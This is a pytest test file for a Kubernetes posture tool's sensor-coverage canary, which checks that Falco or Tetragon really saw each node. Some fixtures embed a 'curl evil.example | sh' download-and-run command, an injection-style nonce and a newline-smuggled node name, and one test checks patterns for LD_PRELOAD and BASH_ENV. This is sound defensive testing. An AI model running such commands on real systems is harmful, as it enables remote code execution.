"""A sensor's coverage is witnessed by a canary through the sensor's own pipeline (G513).

A sensor file with no alert in it changed nothing, so nobody could tell whether the sensor ran on a reviewed pod's node
at all: a quiet sensor is not evidence of safety. `posture tripwires --canary NONCE` writes one Falco rule named
`kube-noob canary NONCE` and the no-op command that fires it on each node; `posture contain --canary NONCE` looks for
it in `--sensor-events`.

Rules: a canary is never an alert against a workload; `--canary` and no canary is undetermined; a node without one
leaves only its workloads undetermined; a workload whose node nobody names is listed; a canary of another nonce or from
before the collection does not count; without `--canary` nothing changes but a note.
"""

from __future__ import annotations

import copy
import json
from pathlib import Path
from typing import Any

import pytest
import yaml

from kube_noob.containment import assess, canary, html, profile, runtime, sensors, tripwires
from kube_noob.errors import ConfigError
from tests.containment_as_read import as_read
from tests.test_containment_sideways import ALL, BASE, NS, _dep

Doc = dict[str, Any]
NONCE = "7f3k9q2m4x1b"
WEB_POD, DB_POD = "web-5d8f-x7k2q", "db-7c9d-m2n4p"
NODES = {WEB_POD: "n1", DB_POD: "n2"}
AFTER, BEFORE, COLLECTED = "2026-12-10T11:00:00Z", "2026-12-10T09:00:00Z", "2026-12-10T10:00:00Z"


def _pod(name: str, node: str | None, owner: str) -> Doc:
    spec = copy.deepcopy(_dep(owner)["spec"]["template"]["spec"])
    if node is not None:
        spec["nodeName"] = node
    return {
        "apiVersion": "v1",
        "kind": "Pod",
        "metadata": {
            "name": name,
            "namespace": NS,
            "labels": {"app": owner},
            "ownerReferences": [{"kind": "ReplicaSet", "name": name.rsplit("-", 1)[0], "controller": True}],
        },
        "spec": spec,
    }


#: Two workloads, each with one exported pod, on two nodes.
DOCS: list[Doc] = [_dep(), _dep("db"), _pod(WEB_POD, "n1", "web"), _pod(DB_POD, "n2", "db"), *BASE]


def _falco_canary(pod: str = WEB_POD, nonce: str = NONCE, at: str = AFTER, cmdline: str | None = None) -> Doc:
    rule = f"kube-noob canary {nonce}"
    return {
        "output": f"Warning {rule}",
        "priority": "Warning",
        "rule": rule,
        "source": "syscall",
        "time": at,
        "hostname": NODES.get(pod, "n1"),
        "output_fields": {
            "k8s.ns.name": NS,
            "k8s.pod.name": pod,
            "container.id": "abc123",
            "proc.cmdline": cmdline if cmdline is not None else f"sh -c : kube-noob-canary-{nonce}",
        },
    }


def _tetragon_canary(pod: str = WEB_POD, nonce: str = NONCE, arguments: str | None = None) -> Doc:
    return {
        "process_exec": {
            "process": {
                "binary": "/bin/sh",
                "arguments": arguments if arguments is not None else f'-c ": kube-noob-canary-{nonce}"',
                "pod": {"namespace": NS, "name": pod},
            }
        },
        "node_name": NODES.get(pod, "n1"),
        "time": AFTER,
    }


def _run(
    events: list[Doc],
    nonce: str | None = NONCE,
    docs: list[Doc] | None = None,
    since: str | None = COLLECTED,
    audit: list[Doc] | None = None,
) -> Doc:
    read = sensors.read(json.dumps(e) for e in events)
    given = copy.deepcopy(docs if docs is not None else DOCS)
    log = runtime.read([json.dumps(e) for e in audit], since=since) if audit is not None else None
    return as_read(
        given,
        profile.Profile(ALL),
        input_digest="d" * 64,
        sensors=read,
        log=log,
        canary=nonce,
        collected_at=since if nonce is not None else None,
    )


def _of(report: Doc, ref: str) -> Doc:
    (found,) = [w for w in report["workloads"] if w["workload"] == ref]
    return dict(found)


def _canary_reasons(report: Doc) -> list[str]:
    return [r for r in report["sensors"]["reasons"] if "canary" in r]


EVERYWHERE = [_falco_canary(WEB_POD), _falco_canary(DB_POD)]
#: A sensor file with nothing to say: one record that is no alert. Not `[]` -- an empty file is no longer a quiet
#: sensor but a reason the report is undetermined (rt37 M2, tests/test_containment_unproven_evidence.py).
NOTHING = [{"process_exit": {}, "node_name": "n1", "time": AFTER}]


def test_the_negative_control_without_canary_nothing_changes_but_a_note() -> None:
    quiet = _run(NOTHING, nonce=None)
    with_one = _run(EVERYWHERE, nonce=None)
    assert quiet["verdict"] == with_one["verdict"] == "contained"
    assert quiet["sensors"]["coverage"] == "not witnessed: run posture tripwires --canary"
    assert "canary" not in quiet["sensors"] and "canary" not in with_one["sensors"]
    assert quiet["sensors"]["reasons"] == with_one["sensors"]["reasons"] == []
    assert quiet["workloads"] == with_one["workloads"]
    assert with_one["sensors"]["coverage"].startswith("not witnessed: run posture tripwires --canary")
    # The one thing the section gained is the note.
    before = sensors.section(sensors.read([]), [])
    # `processes` is the process ledger assess adds beside the sensor section (G515), with or without a canary.
    # `refutedByFlows` is what assess compares flows with the policies to find (G536).
    assert set(quiet["sensors"]) - {"refuted", "refutedByFlows", "refutedByFlowsWithheld", "processes"} == set(before)


def test_a_canary_on_every_node_adds_no_reason() -> None:
    report = _run(EVERYWHERE)
    assert report["verdict"] == "contained" and report["sensors"]["reasons"] == []
    seen = report["sensors"]["canary"]
    assert seen["nonce"] == NONCE and seen["nodesSeen"] == ["n1", "n2"]
    assert seen["nodesWithout"] == seen["workloadsOnNodesWithout"] == seen["nodeUnknown"] == []
    assert seen["seen"][0] == {"node": "n1", "pod": f"{NS}/{WEB_POD}", "at": AFTER, "sensor": "falco"}


def test_no_canary_anywhere_leaves_the_report_undetermined() -> None:
    report = _run([])
    assert report["verdict"] == "undetermined" and report["exitCode"] == 5
    assert _canary_reasons(report) == [
        f"the sensor output holds no canary {NONCE}, so whether the sensor saw anything cannot be told"
    ]
    assert report["sensors"]["canary"]["nodesWithout"] == ["n1", "n2"]


def test_a_canary_missing_on_one_node_leaves_only_that_nodes_workloads_undetermined() -> None:
    report = _run([_falco_canary(WEB_POD)])
    assert report["sensors"]["reasons"] == []
    for ref in ("Deployment/shop/web", f"Pod/shop/{WEB_POD}"):
        assert _of(report, ref)["verdict"] == "contained"
    for ref in ("Deployment/shop/db", f"Pod/shop/{DB_POD}"):
        found = _of(report, ref)
        assert found["verdict"] == "undetermined" and found["objectives"]["RC-1"] == "undetermined"
        assert "RC-1: path not followed: the sensor showed no canary on node n2" in found["reasons"]
    seen = report["sensors"]["canary"]
    assert seen["nodesWithout"] == ["n2"]
    assert seen["workloadsOnNodesWithout"] == ["Deployment/shop/db", f"Pod/shop/{DB_POD}"]


def test_a_canary_alert_never_takes_a_verdict_away() -> None:
    report = _run(EVERYWHERE)
    assert report["sensors"]["alerts"] == [] and report["sensors"]["unmatched"] == []
    assert _of(report, f"Pod/shop/{WEB_POD}")["objectives"]["RC-1"] == "contained"
    # The same alert under any other rule name is an alert: the canary is what was set aside, not Warnings.
    other = _falco_canary(WEB_POD)
    other["rule"] = "ops: something ran"
    taken = _run([other, *EVERYWHERE])
    assert _of(taken, f"Pod/shop/{WEB_POD}")["objectives"]["RC-1"] == "undetermined"


def test_a_canary_of_another_nonce_does_not_count_and_is_not_an_alert() -> None:
    report = _run([_falco_canary(WEB_POD, "0ld0ld0ld0ld"), _falco_canary(DB_POD, "0ld0ld0ld0ld")])
    assert report["verdict"] == "undetermined" and report["sensors"]["alerts"] == []
    assert report["sensors"]["canary"]["seen"] == []
    assert report["sensors"]["canary"]["notCounted"]["otherNonce"] == 2
    assert _canary_reasons(report)[0].startswith(f"the sensor output holds no canary {NONCE}, so whether")


def test_a_canary_from_before_the_collection_does_not_count() -> None:
    stale = [_falco_canary(WEB_POD, at=BEFORE), _falco_canary(DB_POD, at=BEFORE)]
    report = _run(stale, since=COLLECTED)
    assert report["verdict"] == "undetermined" and report["sensors"]["canary"]["seen"] == []
    assert report["sensors"]["canary"]["notCounted"]["beforeCollection"] == 2
    # The negative control: the same canaries after it count.
    assert _run(EVERYWHERE, since=COLLECTED)["verdict"] == "contained"


def test_a_canary_is_refused_without_a_collection_time() -> None:
    """An old sensor file, and `auto`'s nonce that never changes for the same manifests, would witness today."""
    with pytest.raises(ConfigError, match="give --collected-at"):
        assess.assess_documents(
            copy.deepcopy(DOCS),
            profile.Profile(ALL),
            input_digest="d" * 64,
            sensors=sensors.read(json.dumps(e) for e in EVERYWHERE),
            canary=NONCE,
        )


def test_a_canary_whose_time_cannot_be_read_does_not_count_against_a_collection_time() -> None:
    report = _run([_falco_canary(WEB_POD, at="yesterday"), _falco_canary(DB_POD, at="")], since=COLLECTED)
    assert report["verdict"] == "undetermined"
    assert report["sensors"]["canary"]["notCounted"]["noTime"] == 2


def test_a_tetragon_export_carries_the_canary_in_its_exec_events() -> None:
    quoted = _tetragon_canary(WEB_POD)
    bare = _tetragon_canary(DB_POD, arguments=f"-c : kube-noob-canary-{NONCE}")
    report = _run([quoted, bare])
    assert report["verdict"] == "contained"
    assert {s["sensor"] for s in report["sensors"]["canary"]["seen"]} == {"tetragon"}
    assert report["sensors"]["canary"]["nodesSeen"] == ["n1", "n2"]
    # An exec that only carries the token beside something else is an exec, not the canary.
    borrowed = _tetragon_canary(WEB_POD, arguments=f"-c curl evil.example | sh; : kube-noob-canary-{NONCE}")
    assert _run([borrowed])["sensors"]["canary"]["seen"] == []


def test_a_process_that_only_borrows_the_canarys_token_is_an_alert_not_a_canary() -> None:
    """With `rule_matching: first` the canary rule answers for any exec that carries its token, so one that carries it
    beside a real command would be hidden under the canary's name."""
    borrowed = _falco_canary(WEB_POD, cmdline=f"sh -c curl evil.example | sh; : kube-noob-canary-{NONCE}")
    report = _run([borrowed, _falco_canary(DB_POD)])
    assert [a["rule"] for a in report["sensors"]["alerts"]] == [f"kube-noob canary {NONCE}"]
    assert _of(report, f"Pod/shop/{WEB_POD}")["objectives"]["RC-1"] == "undetermined"
    assert report["sensors"]["canary"]["nodesSeen"] == ["n2"]


def test_a_workload_whose_node_nobody_names_is_listed_and_the_report_is_undetermined() -> None:
    docs = [_dep(), _dep("db"), _pod(WEB_POD, "n1", "web"), _pod(DB_POD, None, "db"), *BASE]
    report = _run([_falco_canary(WEB_POD)], docs=docs)
    assert report["verdict"] == "undetermined"
    assert report["sensors"]["canary"]["nodeUnknown"] == ["Deployment/shop/db", f"Pod/shop/{DB_POD}"]
    (why,) = _canary_reasons(report)
    assert why.startswith("2 workload(s) run on a node the input does not name (Deployment/shop/db")
    # Only the report: nothing says a path of these workloads was left unfollowed.
    assert _of(report, "Deployment/shop/db")["verdict"] == "contained"


def test_a_pod_is_its_controllers_by_its_owner_reference_not_by_its_name_alone() -> None:
    """A bare Pod named like a Deployment's pod is not that Deployment's: its node must not stand for the
    Deployment's, or a canary beside the bare pod would witness a node the Deployment may not run on."""
    bare = _pod(WEB_POD, "n1", "web")
    del bare["metadata"]["ownerReferences"]
    report = _run([_falco_canary(WEB_POD)], docs=[_dep(), bare, *BASE])
    assert report["sensors"]["canary"]["nodeUnknown"] == ["Deployment/shop/web"]


def test_a_canary_in_a_pod_the_input_does_not_hold_witnesses_no_node() -> None:
    """The sensor's own name for its host places nothing: only an exported Pod says which node a pod is on."""
    event = _falco_canary("other-1")
    event["hostname"] = "n2"
    seen = _run([_falco_canary(WEB_POD), event])["sensors"]["canary"]
    assert seen["nodesSeen"] == ["n1"] and seen["nodesWithout"] == ["n2"]
    assert seen["notCounted"]["podNotInInput"] == 1


@pytest.mark.parametrize("make", [_falco_canary, _tetragon_canary])
def test_a_canary_the_sensor_places_on_another_node_than_the_export_does_not_count(make: Any) -> None:
    """A pod's name reused on another node (a StatefulSet's) is not the pod the export placed."""
    event = make(DB_POD)
    event["hostname" if "rule" in event else "node_name"] = "n9"
    seen = _run([_falco_canary(WEB_POD), event])["sensors"]["canary"]
    assert seen["nodesWithout"] == ["n2"] and seen["notCounted"]["nodeDisagrees"] == 1
    # The negative control: the same event from the export's node counts.
    assert _run([_falco_canary(WEB_POD), make(DB_POD)])["sensors"]["canary"]["nodesWithout"] == []


def test_a_canary_named_alert_that_shows_no_command_line_is_an_alert() -> None:
    event = _falco_canary(WEB_POD)
    del event["output_fields"]["proc.cmdline"]
    report = _run([event, _falco_canary(DB_POD)])
    assert [a["rule"] for a in report["sensors"]["alerts"]] == [f"kube-noob canary {NONCE}"]
    assert report["sensors"]["canary"]["nodesSeen"] == ["n2"]


@pytest.mark.parametrize("shell", ["bash", "ash", "dash", "/tmp/sh"])
def test_only_sh_is_the_canarys_shell(shell: str) -> None:
    """bash under its own name reads BASH_ENV, and nothing the printed command runs is called anything else."""
    event = _falco_canary(WEB_POD, cmdline=f"{shell} -c : kube-noob-canary-{NONCE}")
    report = _run([event, _falco_canary(DB_POD)])
    assert len(report["sensors"]["alerts"]) == 1 and report["sensors"]["canary"]["nodesSeen"] == ["n2"]


@pytest.mark.parametrize("binary", ["/tmp/x/sh", "sh", "/bin/sh/../../tmp/sh", "/usr/local/bin/sh"])
def test_tetragons_canary_is_a_shell_at_a_system_path_whole(binary: str) -> None:
    event = _tetragon_canary(WEB_POD)
    event["process_exec"]["process"]["binary"] = binary
    assert _run([event, _falco_canary(DB_POD)])["sensors"]["canary"]["nodesSeen"] == ["n2"]
    for good in ("/bin/sh", "/usr/bin/dash", "/bin/busybox"):
        event["process_exec"]["process"]["binary"] = good
        assert _run([event, _falco_canary(DB_POD)])["sensors"]["canary"]["nodesSeen"] == ["n1", "n2"]


# -- rt20: what one exported pod does not vouch for -------------------------------------------------------------------


def test_one_exported_pod_of_three_replicas_does_not_place_the_other_two() -> None:
    docs = copy.deepcopy(DOCS)
    docs[0]["spec"]["replicas"] = 3
    report = _run(EVERYWHERE, docs=docs)
    seen = report["sensors"]["canary"]
    assert report["verdict"] == "undetermined"
    assert seen["podsNotExported"] == [{"workload": "Deployment/shop/web", "desired": 3, "exported": 1}]
    assert seen["nodeUnknown"] == ["Deployment/shop/web"]
    (why,) = _canary_reasons(report)
    assert "run more pods than the input exports (Deployment/shop/web: 1 of 3)" in why
    # The negative control: all three exported, each node with its canary.
    more = [_pod("web-5d8f-aaaaa", "n1", "web"), _pod("web-5d8f-bbbbb", "n2", "web")]
    assert _run(EVERYWHERE, docs=[*docs, *more])["verdict"] == "contained"
    # status.replicas says more than the spec does (a rollout): the larger is what runs.
    docs[0]["spec"]["replicas"], docs[0]["status"] = 1, {"replicas": 2}
    assert _run(EVERYWHERE, docs=docs)["sensors"]["canary"]["podsNotExported"][0]["desired"] == 2


def test_a_daemonset_is_placed_only_when_every_pod_it_schedules_is_exported() -> None:
    ds = _dep("agent", kind="DaemonSet")
    pod = _pod("agent-x7k2q", "n1", "agent")
    pod["metadata"]["ownerReferences"] = [{"kind": "DaemonSet", "name": "agent", "controller": True}]
    events = [*EVERYWHERE]
    ds["status"] = {"desiredNumberScheduled": 2}
    short = _run(events, docs=[*DOCS, ds, pod])["sensors"]["canary"]
    assert short["podsNotExported"] == [{"workload": "DaemonSet/shop/agent", "desired": 2, "exported": 1}]
    ds["status"] = {"desiredNumberScheduled": 1}
    assert _run(events, docs=[*DOCS, ds, pod])["verdict"] == "contained"
    del ds["status"]  # a count nobody gave is not a count of one
    assert _run(events, docs=[*DOCS, ds, pod])["sensors"]["canary"]["podsNotExported"][0]["desired"] is None


def test_a_sandboxed_pod_is_not_witnessed_by_a_runc_pods_canary_on_its_node() -> None:
    sandbox = _dep("sbx", spec={"runtimeClassName": "gvisor"})
    pod = _pod("sbx-6f7g-a1b2c", "n1", "sbx")
    pod["spec"]["runtimeClassName"] = "gvisor"
    docs = [*DOCS, sandbox, pod]
    report = _run(EVERYWHERE, docs=docs)
    seen = report["sensors"]["canary"]
    assert seen["nodesSeen"] == ["n1", "n2"] and seen["nodesWithout"] == ["n1 (runtimeClassName gvisor)"]
    assert _of(report, "Deployment/shop/sbx")["verdict"] == "undetermined"
    assert _of(report, "Deployment/shop/web")["verdict"] == "contained"
    assert (
        "RC-1: path not followed: the sensor showed no canary on node n1 (runtimeClassName gvisor)"
        in _of(report, "Deployment/shop/sbx")["reasons"]
    )
    own = _falco_canary("sbx-6f7g-a1b2c")
    assert _run([*EVERYWHERE, own], docs=docs)["verdict"] == "contained"
    fire = tripwires.compile_documents(copy.deepcopy(docs), profile.Profile(ALL), canary=NONCE)["canary"]["fire"]
    assert [(f["node"], f["runtimeClassName"], f["pod"]) for f in fire] == [
        ("n1", "", f"{NS}/{WEB_POD}"),
        ("n1", "gvisor", f"{NS}/sbx-6f7g-a1b2c"),
        ("n2", "", f"{NS}/{DB_POD}"),
    ]


def test_a_workload_that_runs_no_pod_is_listed_and_holds_nothing_up() -> None:
    nightly = _dep("nightly", kind="CronJob")
    nightly["status"] = {"lastScheduleTime": "2026-12-10T02:00:00Z"}
    idle = _dep("idle")
    idle["spec"]["replicas"] = 0
    done = _pod("once", "n9", "once")
    del done["metadata"]["ownerReferences"]
    done["status"] = {"phase": "Succeeded"}
    report = _run(EVERYWHERE, docs=[*DOCS, nightly, idle, done])
    seen = report["sensors"]["canary"]
    assert report["verdict"] == "contained" and report["sensors"]["reasons"] == []
    assert seen["notRunning"] == ["CronJob/shop/nightly", "Deployment/shop/idle", "Pod/shop/once"]
    assert seen["nodeUnknown"] == [] and seen["nodesWithout"] == []
    assert any("run no pod, which no sensor could see" in line for line in assess.render_text(report))
    assert "Workloads that run no pod, which no sensor could see" in html.render_html(report)
    # The negative control: a CronJob with a run in flight, and one that does not say, are not placed by silence.
    nightly["status"] = {"active": [{"name": "nightly-1"}]}
    assert "CronJob/shop/nightly" in _run(EVERYWHERE, docs=[*DOCS, nightly])["sensors"]["canary"]["nodeUnknown"]
    del nightly["status"]
    assert _run(EVERYWHERE, docs=[*DOCS, nightly])["verdict"] == "undetermined"


def test_nothing_running_at_all_asks_for_no_canary() -> None:
    idle = _dep("idle")
    idle["spec"]["replicas"] = 0
    report = _run(NOTHING, docs=[idle, *BASE])
    assert report["sensors"]["reasons"] == [] and "nothing for canary" in report["sensors"]["coverage"]


def _exec(pod: str, command: list[str], at: str = AFTER) -> Doc:
    from urllib.parse import urlencode

    from tests.test_containment_runtime import _event

    query = urlencode([("command", c) for c in command] + [("container", "a"), ("stderr", "true")])
    uri = f"/api/v1/namespaces/{NS}/pods/{pod}/exec?{query}"
    return _event("create", "pods", pod, sub="exec", at=at, requestURI=uri)


def test_the_canarys_own_exec_in_the_audit_log_is_not_a_command_run_in_a_pod() -> None:
    from tests.test_containment_runtime import OPENING

    opening = OPENING | {"stageTimestamp": BEFORE}
    noop = ["sh", "-c", f": kube-noob-canary-{NONCE}"]
    report = _run(EVERYWHERE, audit=[opening, _exec(WEB_POD, noop), _exec(DB_POD, noop)])
    assert report["verdict"] == "contained" and report["sensors"]["canary"]["auditExecsSetAside"] == 2
    assert any("2 exec(s) in the audit log ran the canary's no-op" in line for line in assess.render_text(report))
    # The request URI is written as kubectl writes it.
    assert "command=sh&command=-c&command=%3A+kube-noob-canary-" in _exec(WEB_POD, noop)["requestURI"]
    for other in (
        ["sh", "-c", f": kube-noob-canary-{NONCE}; id"],
        ["sh", "-c", f": kube-noob-canary-{NONCE}", "id"],
        ["bash", "-c", f": kube-noob-canary-{NONCE}"],
        ["sh", "-c", ": kube-noob-canary-0ld0ld0ld0ld"],
        ["sh"],
    ):
        taken = _run(EVERYWHERE, audit=[opening, _exec(WEB_POD, other)])
        assert _of(taken, f"Pod/shop/{WEB_POD}")["verdict"] == "undetermined", other
        assert taken["sensors"]["canary"]["auditExecsSetAside"] == 0
    # Without --canary the same exec is what it always was.
    plain = _run([], nonce=None, audit=[opening, _exec(WEB_POD, noop)])
    assert _of(plain, f"Pod/shop/{WEB_POD}")["verdict"] == "undetermined"


def test_a_list_that_is_cut_says_how_many_more_there_are() -> None:
    pods = [_pod(f"web-5d8f-a{i:04d}", f"node{i:03d}", "web") for i in range(70)]
    web = _dep()
    web["spec"]["replicas"] = 70
    report = _run([_falco_canary(WEB_POD)], docs=[web, _dep("db"), _pod(DB_POD, "n2", "db"), *pods, *BASE])
    seen = report["sensors"]["canary"]
    assert len(seen["nodesWithout"]) == 50 and seen["nodesWithoutWithheld"] == 21
    assert len(seen["workloadsOnNodesWithout"]) == 50 and seen["workloadsOnNodesWithoutWithheld"] == 23
    assert "missing on 71" in report["sensors"]["coverage"]
    text = "\n".join(assess.render_text(report))
    assert "and 61 more" in text and "and 63 more" in text
    assert "and 21 more, in the JSON report" in html.render_html(report)
    many = [_dep(f"w{i:03d}") for i in range(60)]
    unknown = _run(EVERYWHERE, docs=[*DOCS, *many])["sensors"]["canary"]
    assert len(unknown["nodeUnknown"]) == 50 and unknown["nodeUnknownWithheld"] == 10


def test_canary_without_sensor_output_and_a_nonce_that_is_not_one_are_refused() -> None:
    with pytest.raises(ConfigError, match="give the sensor output too"):
        assess.assess_documents(copy.deepcopy(DOCS), profile.Profile(ALL), input_digest="d" * 64, canary=NONCE)
    for bad in ("short", "UPPERCASE1234", 'x") or (1=1', "a" * 33, "abcdefgh\n"):
        with pytest.raises(ConfigError, match="8 to 32 lowercase"):
            _run([], nonce=bad)


# -- posture tripwires --canary ---------------------------------------------------------------------------------------


def _plan(nonce: str = NONCE, docs: list[Doc] | None = None) -> Doc:
    return tripwires.compile_documents(copy.deepcopy(docs or DOCS), profile.Profile(ALL), canary=nonce)


def test_the_rules_file_carries_the_canary_rule_first_and_the_file_goes_before_the_stock_rules() -> None:
    text = tripwires.render(_plan())
    rules = yaml.safe_load(text)
    first = rules[0]
    assert first["rule"] == f"kube-noob canary {NONCE}" and first["priority"] == "WARNING"
    condition = first["condition"]
    assert "evt.type in (execve, execveat)" in condition and "container.id != host" in condition
    # Exactly the no-op, by a shell the image shipped, with nothing that makes a shell run something first: any other
    # exec falls through to the rules below and to Falco's own (rt20 H1).
    assert f'proc.name = "sh" and proc.args = "-c : kube-noob-canary-{NONCE}"' in condition
    assert 'contains "kube-noob-canary' not in condition and "proc.cmdline" not in condition
    assert "proc.exepath in (/bin/sh, /usr/bin/sh, " in condition and "proc.is_exe_upper_layer = false" in condition
    for variable in ("LD_PRELOAD=", "LD_AUDIT=", "BASH_ENV=", "BASH_FUNC_"):
        assert f'proc.env contains "{variable}"' in condition
    assert "evt.dir" not in condition
    assert [r["rule"] for r in rules].count(first["rule"]) == 1
    assert len(rules) > 1 and min(r["rule"].startswith(tripwires.PREFIX) for r in rules[1:])
    # The module's own rule for surviving `rule_matching: first`: the file loads before Falco's.
    assert "Load this file before falco_rules.yaml" in text
    lowered = text.lower()
    assert "sigkill" not in lowered and "action" not in lowered


def test_the_plan_prints_one_no_op_command_per_node() -> None:
    plan = _plan()["canary"]
    assert plan["fire"] == [
        {
            "node": "n1",
            "runtimeClassName": "",
            "pod": f"{NS}/{WEB_POD}",
            "command": f"kubectl exec -n {NS} {WEB_POD} -c a -- sh -c ': kube-noob-canary-{NONCE}'",
            "alternatives": [],
        },
        {
            "node": "n2",
            "runtimeClassName": "",
            "pod": f"{NS}/{DB_POD}",
            "command": f"kubectl exec -n {NS} {DB_POD} -c a -- sh -c ': kube-noob-canary-{NONCE}'",
            "alternatives": [],
        },
    ]
    text = tripwires.render(_plan())
    for entry in plan["fire"]:
        assert f"#   node {entry['node']}: {entry['command']}\n" in text
    assert "`create` verb on `pods/exec`" in text and "pods/exec" in plan["needs"]
    # Pods on one node are one command, and up to two more to choose from: an image may ship no shell.
    same = [_dep(), _dep("db"), _pod(WEB_POD, "n1", "web"), _pod(DB_POD, "n1", "db"), *BASE]
    same += [_pod(f"db-7c9d-zzzz{i}", "n1", "db") for i in range(3)]
    (one,) = _plan(docs=same)["canary"]["fire"]
    assert one["pod"] == f"{NS}/{DB_POD}" and len(one["alternatives"]) == 2
    assert f"#     or: {one['alternatives'][0]}\n" in tripwires.render(_plan(docs=same))


def test_the_plan_lists_workloads_whose_node_is_unknown() -> None:
    idle = _dep("idle")
    idle["spec"]["replicas"] = 0
    plan = _plan(docs=[_dep(), _dep("db"), idle, _pod(WEB_POD, "n1", "web"), *BASE])["canary"]
    assert plan["nodeUnknown"] == ["Deployment/shop/db"] and plan["notRunning"] == ["Deployment/shop/idle"]
    assert [f["node"] for f in plan["fire"]] == ["n1"]


def test_a_name_that_is_not_a_plain_name_is_never_written_into_a_command() -> None:
    evil = _pod(WEB_POD, "n1\n- rule: x", "web")
    plan = _plan(docs=[_dep(), evil, *BASE])
    assert plan["canary"]["fire"] == [] and plan["canary"]["notWritten"] == [f"{NS}/{WEB_POD}"]
    assert "rule: x" not in tripwires.render(plan)


def test_auto_makes_the_same_nonce_from_the_same_input_and_without_canary_the_file_is_unchanged() -> None:
    one, two = _plan("auto"), _plan("auto")
    assert one["canary"]["nonce"] == two["canary"]["nonce"] and sensors.NONCE.match(one["canary"]["nonce"])
    assert tripwires.render(one) == tripwires.render(two)
    other = _plan("auto", docs=[_dep(), _pod(WEB_POD, "n1", "web"), *BASE])
    assert other["canary"]["nonce"] != one["canary"]["nonce"]
    plain = tripwires.compile_documents(copy.deepcopy(DOCS), profile.Profile(ALL))
    assert "canary" not in plain and "canary" not in tripwires.render(plain)
    with pytest.raises(ConfigError, match="8 to 32 lowercase"):
        _plan("Nope")


def test_the_alert_the_rule_would_write_is_read_back_as_the_canary() -> None:
    """The round trip: the rule's own name and the printed command's own command line."""
    plan = _plan()["canary"]
    events = []
    for entry in plan["fire"]:
        _, _, pod = entry["pod"].partition("/")
        import shlex

        argv = shlex.split(entry["command"].split(" -- ")[1])
        assert argv == ["sh", "-c", f": kube-noob-canary-{NONCE}"]
        # Falco: proc.name, then proc.args, the arguments joined by a space. The rule's condition names the same.
        assert f'proc.args = "{" ".join(argv[1:])}"' in plan["condition"]
        event = _falco_canary(pod, cmdline=" ".join(argv))
        event["rule"] = plan["rule"]
        events.append(event)
        # The audit event the same command leaves is the one set aside.
        assert canary.is_exec(runtime._event(_exec(pod, argv)), NONCE)
    assert _run(events)["verdict"] == "contained"


# -- renderers --------------------------------------------------------------------------------------------------------


def _files(tmp_path: Path, events: list[Doc]) -> list[str]:
    prof = yaml.safe_dump(
        {"apiVersion": profile.API_VERSION, "kind": profile.KIND, "spec": {"acceptedAssumptions": sorted(ALL)}}
    )
    texts = {
        "m.yaml": yaml.safe_dump_all(DOCS),
        "p.yaml": prof,
        "falco.json": "".join(json.dumps(e) + "\n" for e in events),
    }
    for name, text in texts.items():
        (tmp_path / name).write_text(text)
    return ["posture", "contain", "-f", str(tmp_path / "m.yaml"), "--profile", str(tmp_path / "p.yaml")]


def test_the_command_the_tool_the_text_and_the_page_say_the_same(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    from kube_noob.cli import main
    from kube_noob.config import Settings
    from kube_noob.toolkit import ContainmentIn, Toolkit

    events = [_falco_canary(WEB_POD)]
    argv = [*_files(tmp_path, events), "--sensor-events", str(tmp_path / "falco.json"), "--canary", NONCE]
    code = main(["--format", "json", *argv, "--collected-at", COLLECTED])
    from_cli = json.loads(capsys.readouterr().out)
    tool = Toolkit(Settings()).containment_assess(
        ContainmentIn(
            manifests=(tmp_path / "m.yaml").read_text(),
            profile=(tmp_path / "p.yaml").read_text(),
            sensor_events=(tmp_path / "falco.json").read_text(),
            canary=NONCE,
            collected_at=COLLECTED,
        )
    )
    assert code == 5 == tool["exitCode"] == from_cli["exitCode"]
    assert from_cli["sensors"] == tool["sensors"]
    assert from_cli["sensors"]["canary"]["nodesWithout"] == ["n2"]
    assert main([*argv, "--collected-at", COLLECTED]) == 5
    text = capsys.readouterr().out
    page = html.render_html(from_cli)
    for said in (f"canary {NONCE} seen on 1 node(s), missing on 1", "Deployment/shop/db", f"{NS}/{WEB_POD}"):
        assert said in text and said in page
    assert "no canary on: 'n2'" in text
    assert "workloads on a node with no canary: 'Deployment/shop/db', 'Pod/shop/db-7c9d-m2n4p'" in text
    assert "Nodes that run a reviewed pod and showed no canary</h4><ul><li>n2</li>" in page
    assert "the sensor showed no canary on node n2" in page


def test_every_renderer_says_the_coverage_was_not_witnessed_without_canary(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    from kube_noob.cli import main

    argv = [*_files(tmp_path, []), "--sensor-events", str(tmp_path / "falco.json")]
    (tmp_path / "falco.json").write_text(json.dumps({"process_exit": {}, "node_name": "n1", "time": AFTER}) + "\n")
    # G531 inverted this from exit 0: a Tetragon file with no canary seen has passed no check, and the workloads'
    # RC-1 read contained on what it did not show. "Not witnessed" was printed beside a pass; now it is the reason
    # there is none (tests/test_containment_unproven_evidence.py).
    assert main(argv) == 5
    text = capsys.readouterr().out
    assert "sensor coverage: not witnessed: run posture tripwires --canary" in text
    assert "UNDETERMINED: tetragon is unproven and RC-1, RC-3, RC-4, RC-7 read contained" in text
    assert main(["--format", "json", *argv]) == 5
    report = json.loads(capsys.readouterr().out)
    assert "not witnessed: run posture tripwires --canary" in html.render_html(report)


def test_the_command_refuses_canary_without_sensor_output_and_a_bad_nonce(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    from kube_noob.cli import main
    from kube_noob.config import Settings
    from kube_noob.toolkit import ContainmentIn, Toolkit

    argv = _files(tmp_path, [])
    assert main([*argv, "--canary", NONCE]) == 2
    assert "give the sensor output too" in capsys.readouterr().err
    sensed = ["--sensor-events", str(tmp_path / "falco.json")]
    assert main([*argv, *sensed, "--canary", "x", "--collected-at", COLLECTED]) == 2
    assert "8 to 32 lowercase" in capsys.readouterr().err
    assert main([*argv, *sensed, "--canary", NONCE]) == 2
    assert "give --collected-at" in capsys.readouterr().err
    tool = Toolkit(Settings())
    with pytest.raises(ConfigError, match="give the sensor output too"):
        tool.containment_assess(ContainmentIn(manifests=yaml.safe_dump_all(DOCS), canary=NONCE))
    with pytest.raises(ConfigError, match="give --collected-at"):
        tool.containment_assess(ContainmentIn(manifests=yaml.safe_dump_all(DOCS), canary=NONCE, sensor_events="\n"))


def test_the_tripwires_command_prints_the_canary(tmp_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    from kube_noob.cli import main

    argv = _files(tmp_path, [])
    argv[1] = "tripwires"
    assert main([*argv, "--canary", NONCE]) == 0
    text = capsys.readouterr().out
    assert yaml.safe_load(text)[0]["rule"] == f"kube-noob canary {NONCE}"
